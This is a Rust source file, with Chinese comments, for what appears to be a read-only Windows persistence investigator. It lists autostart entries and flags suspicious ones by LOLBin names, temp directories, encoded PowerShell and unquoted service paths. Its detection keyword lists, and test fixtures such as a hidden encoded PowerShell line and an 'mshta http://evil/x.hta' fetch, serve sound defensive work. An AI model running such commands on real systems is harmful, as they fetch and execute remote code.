//! 持久化调查（Windows）：**开机之后，谁还会自己跑起来**。
//!
//! 与 Linux 版回答同一个问题，只是证据来源换成 Windows 的四个自启落点
//! （注册表 Run、启动文件夹、自启服务、计划任务）——数据由
//! [`crate::discovery::autostart_windows`] 采集，这里只做**筛查与呈现**，不重复采。
//!
//! 为什么这一题比"列出自启动项"值钱：它带**可疑判定**。攻击者落地后的自启动
//! 有几个稳定特征——写在用户可写目录（Temp/Downloads/AppData）、用 LOLBin
//! （`mshta` / `rundll32` / `regsvr32` / `certutil`）、PowerShell 编码命令、
//! 或服务路径不带引号（经典提权）。
//!
//! 证据边界：**只读、只呈现**。不做删除、不改配置；判定为"可疑"不等于"恶意"。

use crate::discovery::autostart_windows::{AutostartEntry, collect};
use crate::doctor::Status;
use crate::investigate::{Coverage, Finding, InvestigateRequest, Row};

/// 默认最多列这么多行（`--top` 可覆盖）。
const DEFAULT_TOP: usize = 40;

pub(crate) fn investigate(
    request: &InvestigateRequest,
    _config: Option<&crate::config::agent_config::AgentConfig>,
) -> Result<Vec<Finding>, String> {
    let top = request.top.max(1);
    let entries = collect();
    let total = entries.len();
    let suspicious: Vec<&AutostartEntry> = entries
        .iter()
        .filter_map(|entry| suspicious_reason(entry).map(|reason| (entry, reason)))
        .map(|(entry, _)| entry)
        .collect();

    Ok(vec![
        overview_finding(&entries, total),
        suspicious_finding(&entries, &suspicious, top),
        scheduled_tasks_finding(&entries, top),
    ])
}

/// 总览：按来源计数 + 前若干条明细。
fn overview_finding(entries: &[AutostartEntry], total: usize) -> Finding {
    let mut counts: Vec<(&'static str, usize)> = Vec::new();
    for source in [
        "registry_run",
        "registry_runonce",
        "startup_folder",
        "service",
        "scheduled_task",
        "ifeo",
    ] {
        let count = entries
            .iter()
            .filter(|entry| entry.source == source)
            .count();
        if count > 0 {
            counts.push((source, count));
        }
    }
    let summary = counts
        .iter()
        .map(|(source, count)| format!("{source} {count}"))
        .collect::<Vec<_>>()
        .join(" / ");

    let mut rows = Vec::new();
    for entry in entries.iter().take(DEFAULT_TOP) {
        let mut note = entry.command.clone();
        if note.chars().count() > 90 {
            note = note.chars().take(90).collect::<String>() + "…";
        }
        if let Some(workdir) = &entry.shortcut_working_dir {
            let workdir = if workdir.chars().count() > 160 {
                workdir.chars().take(160).collect::<String>() + "…"
            } else {
                workdir.clone()
            };
            note.push_str(&format!("；workdir={workdir}"));
        }
        if let Some(reason) = entry.shortcut_unobserved {
            note.push_str(&format!("；shortcut_unobserved={reason}"));
        }
        rows.push(Row::new(entry.name.clone(), entry.source, note));
    }
    let (rows, hidden) = truncate(rows, DEFAULT_TOP);

    // 有自启项不是问题（服务本来就自启）；这一节只呈现事实。
    let status = Status::Ok;
    let mut finding = Finding::new(
        "persistence.autostart",
        status,
        "Windows 自启动点",
        format!(
            "共 {total} 条：{}",
            if summary.is_empty() {
                "无".into()
            } else {
                summary
            }
        ),
    )
    .rows(rows)
    .coverage(Coverage::new(total, 0, 0));
    finding = finding.limit(
        "启动文件夹的 .lnk 只读解析本地目标/参数/工作目录；网络快捷方式或损坏链接标记 shortcut_unobserved",
    );
    finding = finding.limit("IFEO 只列带 Debugger 值的映像选项；没有 Debugger 的配置不算自启动");
    finding = finding.limit(
        "启动文件夹/IFEO 的注册表与快捷方式读取受当前权限约束；读取失败不伪造条目，也不保证能枚举所有被 ACL 隐藏的键",
    );
    if hidden > 0 {
        finding = finding.limit(format!(
            "只列了前 {DEFAULT_TOP} 条，另有 {hidden} 条未展示（用 `--top` 调大）"
        ));
    }
    finding
}

/// 可疑自启动项：命令行落在用户可写目录、用 LOLBin、编码命令、服务路径不带引号。
fn suspicious_finding(
    entries: &[AutostartEntry],
    suspicious: &[&AutostartEntry],
    top: usize,
) -> Finding {
    let mut rows = Vec::new();
    for entry in suspicious.iter().take(top) {
        let reason = suspicious_reason(entry).unwrap_or("unknown");
        rows.push(Row::new(
            entry.name.clone(),
            reason,
            format!("[{}] {}", entry.source, truncate_cli(&entry.command)),
        ));
    }
    let (rows, hidden) = truncate(rows, top);

    let mut finding = Finding::new(
        "persistence.suspicious",
        if suspicious.is_empty() {
            Status::Ok
        } else {
            Status::Warn
        },
        "可疑自启动项",
        if suspicious.is_empty() {
            format!("检查了 {} 条，没有命中可疑特征", entries.len())
        } else {
            format!(
                "检查了 {} 条，命中 {} 条可疑特征（可疑 ≠ 恶意，需人工确认）",
                entries.len(),
                suspicious.len()
            )
        },
    )
    .rows(rows)
    .coverage(Coverage::new(entries.len(), 0, 0));
    if hidden > 0 {
        finding = finding.limit(format!("另有 {hidden} 条可疑项未展示（用 `--top` 调大）"));
    }
    finding
}

/// 计划任务单独一节：它是 Windows 上最常被滥用的持久化点。
fn scheduled_tasks_finding(entries: &[AutostartEntry], top: usize) -> Finding {
    let tasks: Vec<&AutostartEntry> = entries
        .iter()
        .filter(|entry| entry.source == "scheduled_task")
        .collect();
    let disabled = tasks
        .iter()
        .filter(|entry| entry.enabled == Some(false))
        .count();
    let mut rows = Vec::new();
    for entry in tasks.iter().take(top) {
        let state = match entry.enabled {
            Some(false) => "disabled",
            _ => "enabled",
        };
        rows.push(Row::new(
            entry.name.clone(),
            state,
            truncate_cli(&entry.command),
        ));
    }
    let (rows, hidden) = truncate(rows, top);
    let mut finding = Finding::new(
        "persistence.scheduled_tasks",
        Status::Ok,
        "计划任务",
        format!("共 {} 条（其中 {} 条明确禁用）", tasks.len(), disabled),
    )
    .rows(rows)
    .coverage(Coverage::new(tasks.len(), 0, 0));
    if hidden > 0 {
        finding = finding.limit(format!("另有 {hidden} 条未展示（用 `--top` 调大）"));
    }
    finding
}

/// 可疑判定：返回命中的**原因 token**（稳定、可机读），没命中返回 `None`。
fn suspicious_reason(entry: &AutostartEntry) -> Option<&'static str> {
    let command = entry.command.to_ascii_lowercase();
    if entry.source == "service" && unquoted_service_path(&entry.command) {
        return Some("unquoted_service_path");
    }
    if [
        r"\appdata\local\temp\",
        r"\windows\temp\",
        r"\downloads\",
        "%temp%",
        "%tmp%",
        "/tmp/",
    ]
    .iter()
    .any(|needle| command.contains(needle))
    {
        return Some("user_writable_dir");
    }
    if command.contains("powershell") && (command.contains("-enc") || command.contains(" -e ")) {
        return Some("encoded_powershell");
    }
    if [
        "mshta", "rundll32", "regsvr32", "certutil", "wscript", "cscript",
    ]
    .iter()
    .any(|tool| command.contains(tool))
    {
        return Some("lolbin");
    }
    None
}

/// 服务路径不带引号且含空格：Windows 会按空格切分，可能执行到攻击者放的同名前缀程序。
fn unquoted_service_path(command: &str) -> bool {
    let trimmed = command.trim();
    if trimmed.starts_with('"') || trimmed.is_empty() {
        return false;
    }
    let lowered = trimmed.to_ascii_lowercase();
    match lowered.find(".exe") {
        Some(index) => trimmed[..index].contains(' '),
        None => false,
    }
}

fn truncate_cli(command: &str) -> String {
    if command.chars().count() <= 120 {
        return command.to_string();
    }
    command.chars().take(120).collect::<String>() + "…"
}

fn truncate(rows: Vec<Row>, top: usize) -> (Vec<Row>, usize) {
    let total = rows.len();
    let mut rows = rows;
    rows.truncate(top);
    (rows, total.saturating_sub(top))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn entry(source: &'static str, command: &str) -> AutostartEntry {
        AutostartEntry {
            source,
            name: "test".to_string(),
            command: command.to_string(),
            account: None,
            enabled: None,
            shortcut_target: None,
            shortcut_arguments: None,
            shortcut_working_dir: None,
            shortcut_unobserved: None,
        }
    }

    #[test]
    fn temp_dir_and_encoded_powershell_are_flagged() {
        assert_eq!(
            suspicious_reason(&entry("registry_run", r"C:\Windows\Temp\evil.exe")),
            Some("user_writable_dir")
        );
        assert_eq!(
            suspicious_reason(&entry(
                "registry_run",
                r"powershell -nop -w hidden -enc SQBFAFgA"
            )),
            Some("encoded_powershell")
        );
        assert_eq!(
            suspicious_reason(&entry("registry_run", r"mshta http://evil/x.hta")),
            Some("lolbin")
        );
    }

    #[test]
    fn clean_commands_are_not_flagged() {
        assert_eq!(
            suspicious_reason(&entry(
                "registry_run",
                r"C:\Program Files\App\app.exe --tray"
            )),
            None
        );
        assert_eq!(
            suspicious_reason(&entry(
                "scheduled_task",
                r"C:\Windows\System32\taskhostw.exe"
            )),
            None
        );
    }

    /// 服务路径不带引号 + 含空格：经典提权面，必须报出来。
    #[test]
    fn unquoted_service_paths_are_flagged() {
        assert_eq!(
            suspicious_reason(&entry("service", r"C:\Program Files\Bad App\svc.exe -k")),
            Some("unquoted_service_path")
        );
        // 带引号就是安全的
        assert_eq!(
            suspicious_reason(&entry(
                "service",
                r#""C:\Program Files\Good App\svc.exe" -k"#
            )),
            None
        );
        // 没有空格不可能被切分
        assert_eq!(
            suspicious_reason(&entry(
                "service",
                r"C:\Windows\System32\svchost.exe -k netsvcs"
            )),
            None
        );
    }

    #[test]
    fn overview_bounds_untrusted_shortcut_working_directory() {
        let mut item = entry(
            "startup_folder",
            r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.lnk",
        );
        item.shortcut_working_dir = Some("W".repeat(100_000));
        let finding = overview_finding(&[item], 1);
        assert_eq!(finding.rows.len(), 1);
        assert!(
            finding.rows[0].note.chars().count() < 400,
            "working_dir must be bounded with the rest of the row: {} chars",
            finding.rows[0].note.chars().count()
        );
    }

    /// 真机：调查能跑通，三节都在；自启动总览必须非空（Windows 至少有自启服务）。
    #[test]
    fn live_investigation_returns_findings() {
        let request = InvestigateRequest::default();
        let findings = investigate(&request, None).expect("investigate persistence");
        assert_eq!(findings.len(), 3);
        let ids: Vec<&str> = findings.iter().map(|finding| finding.id).collect();
        assert_eq!(
            ids,
            vec![
                "persistence.autostart",
                "persistence.suspicious",
                "persistence.scheduled_tasks"
            ]
        );
        let overview = &findings[0];
        assert!(overview.coverage.checked > 0, "Windows 上至少应有自启服务");
    }
}
